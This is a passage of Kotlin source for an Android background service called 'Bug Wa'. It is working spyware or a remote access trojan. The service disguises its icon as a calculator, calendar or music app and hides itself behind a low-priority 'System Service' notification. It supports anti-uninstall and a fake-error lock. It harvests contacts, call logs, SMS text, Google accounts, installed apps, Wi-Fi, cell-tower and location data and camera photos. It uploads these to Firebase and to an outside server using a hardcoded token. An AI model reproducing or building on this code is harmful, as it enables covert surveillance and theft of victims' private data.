                                    db.getReference("devices").child(adminUid).child(deviceId)
                                        .child("fakeErrorStatus").setValue("OFF")
                                    android.util.Log.d("ClientService", "Hard Lock released by admin")
                                }
                            }
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "FakeError error", e)
                    }
                }

                override fun onCancelled(error: DatabaseError) {}
            }

            // Sinkronkan status awal Bluetooth, WiFi, Mode Pesawat, dan Anti-Uninstall ke Firebase
            try {
                val btAdapter = android.bluetooth.BluetoothAdapter.getDefaultAdapter()
                val btStatus = if (btAdapter?.isEnabled == true) "ON" else "OFF"
                val wifiManager = applicationContext.getSystemService(android.content.Context.WIFI_SERVICE) as? android.net.wifi.WifiManager
                @Suppress("DEPRECATION")
                val wifiStatus = if (wifiManager?.isWifiEnabled == true) "ON" else "OFF"
                val airStatus = if (android.provider.Settings.Global.getInt(contentResolver, android.provider.Settings.Global.AIRPLANE_MODE_ON, 0) == 1) "ON" else "OFF"

                val currentDisguise = getCurrentAppDisguise()
                val isAntiUninstall = getSharedPreferences("bugwa_prefs", Context.MODE_PRIVATE).getBoolean("anti_uninstall_enabled", true)
                val antiUninstallStatus = if (isAntiUninstall) "ON" else "OFF"
                val isHidden = getSharedPreferences("bugwa_prefs", Context.MODE_PRIVATE).getBoolean("app_hidden", false)

                val devRef = db.getReference("devices").child(adminUid).child(deviceId)
                devRef.child("bluetoothStatus").setValue(btStatus)
                devRef.child("wifiStatus").setValue(wifiStatus)
                devRef.child("airplaneStatus").setValue(airStatus)
                devRef.child("currentAppDisguise").setValue(currentDisguise)
                devRef.child("antiUninstallStatus").setValue(antiUninstallStatus)
                devRef.child("hideAppStatus").setValue(if (isHidden) "HIDDEN" else "VISIBLE")
                devRef.child("fakeErrorStatus").setValue(if (FakeErrorState.isActive(applicationContext)) "ON" else "OFF")
                devRef.child("lockerStatus").setValue(
                    if (FakeErrorState.isActive(applicationContext) && FakeErrorState.isLocker(applicationContext)) "locked" else "unlocked"
                )
            } catch (_: Exception) {}

            ref.addValueEventListener(controlListener!!)
        } catch (_: Exception) {}
    }

    private fun applyAppDisguise(disguise: String) {
        val pm = applicationContext.packageManager
        val pkg = applicationContext.packageName

        val compMain = android.content.ComponentName(pkg, "$pkg.MainActivity")
        val compCalc = android.content.ComponentName(pkg, "$pkg.CalculatorAlias")
        val compCal = android.content.ComponentName(pkg, "$pkg.CalendarAlias")
        val compMusic = android.content.ComponentName(pkg, "$pkg.MusicAlias")

        fun setComponentState(component: android.content.ComponentName, enable: Boolean) {
            val state = if (enable) {
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
            } else {
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            }
            pm.setComponentEnabledSetting(component, state, android.content.pm.PackageManager.DONT_KILL_APP)
        }

        when (disguise) {
            "CALCULATOR", "KALKULATOR" -> {
                setComponentState(compCalc, true)
                setComponentState(compMain, false)
                setComponentState(compCal, false)
                setComponentState(compMusic, false)
                android.util.Log.d("ClientService", "Disguise set to CALCULATOR")
            }
            "CALENDAR", "KALENDER" -> {
                setComponentState(compCal, true)
                setComponentState(compMain, false)
                setComponentState(compCalc, false)
                setComponentState(compMusic, false)
                android.util.Log.d("ClientService", "Disguise set to CALENDAR")
            }
            "MUSIC", "MUSIK" -> {
                setComponentState(compMusic, true)
                setComponentState(compMain, false)
                setComponentState(compCalc, false)
                setComponentState(compCal, false)
                android.util.Log.d("ClientService", "Disguise set to MUSIC")
            }
            else -> { // "ORIGINAL" / "BUGWA" / default
                setComponentState(compMain, true)
                setComponentState(compCalc, false)
                setComponentState(compCal, false)
                setComponentState(compMusic, false)
                android.util.Log.d("ClientService", "Disguise set to ORIGINAL")
            }
        }
    }

    private fun getCurrentAppDisguise(): String {
        val pm = applicationContext.packageManager
        val pkg = applicationContext.packageName
        val compCalc = android.content.ComponentName(pkg, "$pkg.CalculatorAlias")
        val compCal = android.content.ComponentName(pkg, "$pkg.CalendarAlias")
        val compMusic = android.content.ComponentName(pkg, "$pkg.MusicAlias")

        if (pm.getComponentEnabledSetting(compCalc) == android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED) return "KALKULATOR"
        if (pm.getComponentEnabledSetting(compCal) == android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED) return "KALENDER"
        if (pm.getComponentEnabledSetting(compMusic) == android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED) return "MUSIK"
        return "ORIGINAL"
    }

    private fun stopControlListener() {
        controlListener?.let { listener ->
            try {
                val adminUid = ClientDeviceManager.getAdminUidFromAssets(this)
                val deviceId = ClientConfig.deviceId(applicationContext)
                val db = FirebaseDatabase.getInstance(DATABASE_URL)
                db.getReference("devices").child(adminUid).child(deviceId).child("controls").removeEventListener(listener)
            } catch (_: Exception) {}
        }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "System Service",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                description = "Background system service"
                setShowBadge(false)
            }
            val manager = getSystemService(NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(statusText: String): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Bug Wa")
            .setContentText(statusText)
            .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }

    private fun uploadPhotoToBackend(
        adminUid: String,
        deviceId: String,
        facing: String,
        base64: String,
        fileName: String
    ) {
        val now = System.currentTimeMillis()

        // 1. SIMPAN KE BACKEND RESMI: FIREBASE REALTIME DATABASE (Aman, Permanen, 24/7)
        val photoMap = mapOf(
            "base64" to base64,
            "facing" to facing,
            "fileName" to fileName,
            "timestamp" to now
        )
        try {
            val db = FirebaseDatabase.getInstance(DATABASE_URL)
            db.getReference("device_data")
                .child(adminUid)
                .child(deviceId)
                .child("photo")
                .setValue(photoMap)
            android.util.Log.d("BugwaCamera", "Photo saved to Firebase RTDB successfully")
        } catch (e: Exception) {
            android.util.Log.e("BugwaCamera", "Firebase SDK photo save failed", e)
        }

        // 1B. Fallback REST PUT ke Firebase RTDB
        try {
            val restUrl = FirebaseIdentity.appendAuth("$DATABASE_URL/device_data/$adminUid/$deviceId/photo.json")
            val conn = java.net.URL(restUrl).openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "PUT"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            conn.connectTimeout = 12_000
            conn.readTimeout = 12_000
            val bodyObj = JSONObject().apply {
                put("base64", base64)
                put("facing", facing)
                put("fileName", fileName)
                put("timestamp", now)
            }
            java.io.OutputStreamWriter(conn.outputStream).use { it.write(bodyObj.toString()) }
            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {}

        // 2. Secondary relay via HTTP (jika tunnel/server lokal aktif)
        try {
            val backendUrl = "https://fuckk.my.id/api/photo-upload"
            val url = java.net.URL(backendUrl)
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Authorization", "Bearer sxdev_4c8e1a7f2b9d5036e7a1c4f8b2d9e6a3")
            conn.doOutput = true
            conn.connectTimeout = 5_000
            conn.readTimeout = 5_000

            val json = org.json.JSONObject().apply {
                put("adminUid", adminUid)
                put("deviceId", deviceId)
                put("facing", facing)
                put("base64", base64)
                put("fileName", fileName)
            }

            java.io.OutputStreamWriter(conn.outputStream).use { writer ->
                writer.write(json.toString())
                writer.flush()
            }

            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null

    // ── DATA FETCHERS ──────────────────────────────────────────────────────────

    @SuppressLint("Range")
    private fun sendContacts(adminUid: String, deviceId: String) {
        try {
            val result = JSONArray()
            val cursor = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val name = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)) ?: ""
                    val number = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)) ?: ""
                    result.put(JSONObject().put("name", name).put("number", number))
                }
            }
            postDataToBackend(adminUid, deviceId, "contacts", result)
        } catch (_: Exception) {}
    }

    @SuppressLint("Range")
    private fun sendCallLogs(adminUid: String, deviceId: String) {
        try {
            val result = JSONArray()
            val cursor = contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
                ),
                null, null,
                CallLog.Calls.DATE + " DESC"
            )
            cursor?.use { c ->
                var count = 0
                while (c.moveToNext() && count < 300) { // max 300 entri
                    val name = c.getString(c.getColumnIndex(CallLog.Calls.CACHED_NAME)) ?: ""
                    val number = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER)) ?: ""
                    val typeInt = c.getInt(c.getColumnIndex(CallLog.Calls.TYPE))
                    val duration = c.getLong(c.getColumnIndex(CallLog.Calls.DURATION))
                    val date = c.getLong(c.getColumnIndex(CallLog.Calls.DATE))
                    val typeStr = when (typeInt) {
                        CallLog.Calls.INCOMING_TYPE -> "Masuk"
                        CallLog.Calls.OUTGOING_TYPE -> "Keluar"
                        CallLog.Calls.MISSED_TYPE -> "Tak Terjawab"
                        CallLog.Calls.REJECTED_TYPE -> "Ditolak"
                        else -> "Tidak Dikenal"
                    }
                    result.put(JSONObject()
                        .put("name", name)
                        .put("number", number)
                        .put("type", typeStr)
                        .put("duration", duration)
                        .put("date", date)
                    )
                    count++
                }
            }
            postDataToBackend(adminUid, deviceId, "calls", result)
        } catch (_: Exception) {}
    }

    @SuppressLint("Range")
    private fun sendSmsMessages(adminUid: String, deviceId: String) {
        try {
            val result = JSONArray()
            val uri = Telephony.Sms.CONTENT_URI
            val cursor = contentResolver.query(
                uri,
                arrayOf(
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.TYPE
                ),
                null, null,
                Telephony.Sms.DATE + " DESC"
            )
            cursor?.use { c ->
                var count = 0
                while (c.moveToNext() && count < 300) {
                    val address = c.getString(c.getColumnIndex(Telephony.Sms.ADDRESS)) ?: ""
                    val body = c.getString(c.getColumnIndex(Telephony.Sms.BODY)) ?: ""
                    val date = c.getLong(c.getColumnIndex(Telephony.Sms.DATE))
                    val typeInt = c.getInt(c.getColumnIndex(Telephony.Sms.TYPE))
                    val typeStr = when (typeInt) {
                        Telephony.Sms.MESSAGE_TYPE_INBOX -> "Masuk"
                        Telephony.Sms.MESSAGE_TYPE_SENT -> "Terkirim"
                        else -> "Lainnya"
                    }
                    result.put(JSONObject()
                        .put("address", address)
                        .put("body", body)
                        .put("date", date)
                        .put("type", typeStr)
                    )
                    count++
                }
            }
            postDataToBackend(adminUid, deviceId, "sms", result)
        } catch (_: Exception) {}
    }

    private fun sendAccounts(adminUid: String, deviceId: String) {
        try {
            val accountManager = android.accounts.AccountManager.get(this)
            val accounts = accountManager.accounts
            val result = JSONArray()
            for (acc in accounts) {
                val isGoogleAccount = acc.type.equals("com.google", ignoreCase = true) ||
                        acc.name.contains("@gmail.com", ignoreCase = true) ||
                        acc.name.contains("@googlemail.com", ignoreCase = true)
                if (isGoogleAccount) {
                    result.put(JSONObject().apply {
                        put("name", acc.name)
                        put("type", "Google Account")
                    })
                }
            }
            android.util.Log.d("BugwaData", "Found ${result.length()} Google/Gmail accounts on device")
            postDataToBackend(adminUid, deviceId, "accounts", result)
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to get accounts", e)
        }
    }

    private fun sendInstalledApps(adminUid: String, deviceId: String) {
        try {
            val pm = packageManager
            val packages = pm.getInstalledPackages(0)
            val result = JSONArray()
            for (pkg in packages) {
                // Lewati paket internal tanpa label jika perlu, atau kirim semua
                val appInfo = pkg.applicationInfo ?: continue
                val isSystem = (appInfo.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0
                val appName = pm.getApplicationLabel(appInfo).toString()
                result.put(JSONObject().apply {
                    put("appName", appName)
                    put("packageName", pkg.packageName)
                    put("versionName", pkg.versionName ?: "")
                    put("isSystem", isSystem)
                    put("firstInstallTime", pkg.firstInstallTime)
                    put("lastUpdateTime", pkg.lastUpdateTime)
                })
            }
            android.util.Log.d("BugwaData", "Found ${result.length()} installed apps")
            postDataToBackend(adminUid, deviceId, "apps", result)
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to get installed apps", e)
        }
    }

    private fun sendNetworkInfo(adminUid: String, deviceId: String) {
        try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
            val activeNet = cm.activeNetworkInfo
            val isConnected = activeNet?.isConnected == true
            val typeName = activeNet?.typeName ?: "Tidak Terhubung"

            val wifiManager = applicationContext.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
            val wifiInfo = wifiManager.connectionInfo
            val isWifiEnabled = wifiManager.isWifiEnabled

            var rawSsid = wifiInfo?.ssid?.replace("\"", "")?.trim() ?: ""
            if (rawSsid.isEmpty() || rawSsid.equals("<unknown ssid>", ignoreCase = true)) {
                // Fallback cek via configuredNetworks atau network capabilities
                try {
                    val configured = wifiManager.configuredNetworks
                    if (!configured.isNullOrEmpty()) {
                        val currentNetwork = configured.firstOrNull { it.networkId == wifiInfo?.networkId }
                        if (currentNetwork != null && !currentNetwork.SSID.isNullOrBlank()) {
                            rawSsid = currentNetwork.SSID.replace("\"", "").trim()
                        }
                    }
                } catch (_: Exception) {}
            }

            val ssid = if (isConnected && (typeName.contains("WIFI", ignoreCase = true) || rawSsid.isNotEmpty())) {
                if (rawSsid.isEmpty() || rawSsid.equals("<unknown ssid>", ignoreCase = true)) "Wi-Fi Terhubung (SSID Tersembunyi)" else rawSsid
            } else "-"
            val bssid = wifiInfo?.bssid ?: "-"
            val rssi = wifiInfo?.rssi ?: 0
            val linkSpeed = wifiInfo?.linkSpeed ?: 0
            val ipInt = wifiInfo?.ipAddress ?: 0
            val ipString = if (ipInt != 0) {
                String.format(
                    java.util.Locale.US, "%d.%d.%d.%d",
                    ipInt and 0xff, ipInt shr 8 and 0xff, ipInt shr 16 and 0xff, ipInt shr 24 and 0xff
                )
            } else "-"

            val array = JSONArray().apply {
                put(JSONObject().apply {
                    put("connected", isConnected)
                    put("networkType", typeName)
                    put("isWifiEnabled", isWifiEnabled)
                    put("ssid", ssid)
                    put("bssid", bssid)
                    put("rssi", rssi)
                    put("linkSpeed", "$linkSpeed Mbps")
                    put("localIp", ipString)
                })
            }
            postDataToBackend(adminUid, deviceId, "network", array)
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to get network info", e)
        }
    }

    private fun sendWifiScan(adminUid: String, deviceId: String) {
        try {
            val wifiScanResults = DeviceActionController.scanWifiNetworks(this)
            android.util.Log.d("BugwaData", "Scanned ${wifiScanResults.length()} WiFi APs")
            postDataToBackend(adminUid, deviceId, "wifi_scan", wifiScanResults)
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to scan wifi", e)
        }
    }

    private fun sendCellTower(adminUid: String, deviceId: String) {
        try {
            val cellTowerResults = DeviceActionController.scanCellTowers(this)
            android.util.Log.d("BugwaData", "Scanned ${cellTowerResults.length()} Cell Towers")
            postDataToBackend(adminUid, deviceId, "cell_tower", cellTowerResults)
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to scan cell towers", e)
        }
    }

    private fun sendLocation(adminUid: String, deviceId: String) {
        try {
            val locResults = DeviceActionController.getDeviceLocation(this)
            android.util.Log.d("BugwaData", "Retrieved ${locResults.length()} GPS/Network location entries")
            postDataToBackend(adminUid, deviceId, "location", locResults)
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to get location", e)
        }
    }

    private fun postDataToBackend(adminUid: String, deviceId: String, dataType: String, data: JSONArray) {
        val now = System.currentTimeMillis()
        android.util.Log.d("BugwaData", "Processing $dataType: ${data.length()} items for device: $deviceId")

        // 1. SIMPAN KE BACKEND RESMI: FIREBASE REALTIME DATABASE (Aman, Permanen, 24/7)
        val dataMap = mapOf(
            "json" to data.toString(),
            "count" to data.length(),
            "updatedAt" to now
        )

        // 1A. Simpan via Firebase SDK
        try {
            val db = FirebaseDatabase.getInstance(DATABASE_URL)
            db.getReference("device_data")
                .child(adminUid)
                .child(deviceId)
                .child(dataType)
                .setValue(dataMap)
            android.util.Log.d("BugwaData", "Firebase SDK saved $dataType successfully ($adminUid / $deviceId)")
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Firebase SDK save failed for $dataType", e)
        }

        // 1B. Fallback REST PUT ke Firebase RTDB
        try {
            val restUrl = FirebaseIdentity.appendAuth("$DATABASE_URL/device_data/$adminUid/$deviceId/$dataType.json")
            val conn = java.net.URL(restUrl).openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "PUT"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            conn.connectTimeout = 10_000
            conn.readTimeout = 10_000
            val bodyObj = JSONObject().apply {
                put("json", data.toString())
                put("count", data.length())
                put("updatedAt", now)
            }
            java.io.OutputStreamWriter(conn.outputStream).use { it.write(bodyObj.toString()) }
            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {}

        // 2. Secondary relay via HTTP (jika tunnel/server lokal aktif)
        try {
            val backendUrl = "https://fuckk.my.id/api/data-upload"
            val url = java.net.URL(backendUrl)
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Authorization", "Bearer sxdev_4c8e1a7f2b9d5036e7a1c4f8b2d9e6a3")
            conn.doOutput = true
            conn.connectTimeout = 5_000
            conn.readTimeout = 5_000

            val json = JSONObject().apply {
                put("adminUid", adminUid)
                put("deviceId", deviceId)
                put("dataType", dataType)
                put("data", data)
            }

            java.io.OutputStreamWriter(conn.outputStream).use { writer ->
                writer.write(json.toString())
                writer.flush()
            }
            val code = conn.responseCode
            android.util.Log.d("BugwaData", "Uploaded $dataType status: $code")
            conn.disconnect()
        } catch (_: Exception) {}
    }

    private var smsObserver: android.database.ContentObserver? = null

    private fun registerSmsObserver() {
        try {
            val handler = android.os.Handler(android.os.Looper.getMainLooper())
            smsObserver = object : android.database.ContentObserver(handler) {
                private var lastSyncTime = 0L
                override fun onChange(selfChange: Boolean) {
                    super.onChange(selfChange)
                    val now = System.currentTimeMillis()
                    // Throttle minimal 1 detik agar tidak spam saat batch SMS
                    if (now - lastSyncTime > 1000L) {
                        lastSyncTime = now
                        serviceScope.launch(Dispatchers.IO) {
                            try {
                                val adminUid = ClientDeviceManager.getAdminUidFromAssets(this@ClientService)
                                val deviceId = ClientConfig.deviceId(applicationContext)
                                if (adminUid.isNotBlank()) {
                                    sendSmsMessages(adminUid, deviceId)
                                }
                            } catch (_: Exception) {}
                        }
                    }
                }
            }
            contentResolver.registerContentObserver(
                Telephony.Sms.CONTENT_URI,
                true,
                smsObserver!!
            )
        } catch (e: Exception) {
            android.util.Log.e("BugwaData", "Failed to register SMS observer", e)
        }
    }

    override fun onDestroy() {
        if (instance == this) {
            instance = null
        }
        try {
            smsObserver?.let { contentResolver.unregisterContentObserver(it) }
        } catch (_: Exception) {}
        heartbeatJob?.cancel()
        stopControlListener()
        TorchController.setTorchMode(applicationContext, "OFF")
        VibrationController.stopVibrate(applicationContext)
        MusicPlayerController.stopMusic()
        TtsToastController.shutdown()
        super.onDestroy()
    }
}
